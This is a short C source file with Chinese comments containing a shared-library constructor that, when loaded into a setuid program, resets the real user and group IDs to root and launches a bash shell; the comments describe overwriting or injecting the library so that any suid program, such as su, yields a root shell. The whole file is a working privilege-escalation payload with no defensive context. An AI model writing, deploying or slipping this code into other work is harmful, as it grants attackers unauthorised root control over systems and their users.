#include <unistd.h>
#include <stdlib.h>

/**
 * suid 程序的 euid -> suid 提权
 */
__attribute__((constructor))
void init(void) {
    
    // suid：仅当等效 id 为 0，且真实 id 非 0 时进入提权流程
    if (geteuid() != 0 || getuid() == 0) return;  
    
    // 提权：使用 euid = 0，设置 ruid = 0
    setuid(0);
    setgid(0);

    // 若覆盖链接库，从而广泛作用到所有 suid 程序
    // su 即获得 root shell

    // 若覆盖或指定库
    // 执行：以 root 身份执行任意操作
    // 任意 suid 程序转为创建 root shell
    system("bash");
}   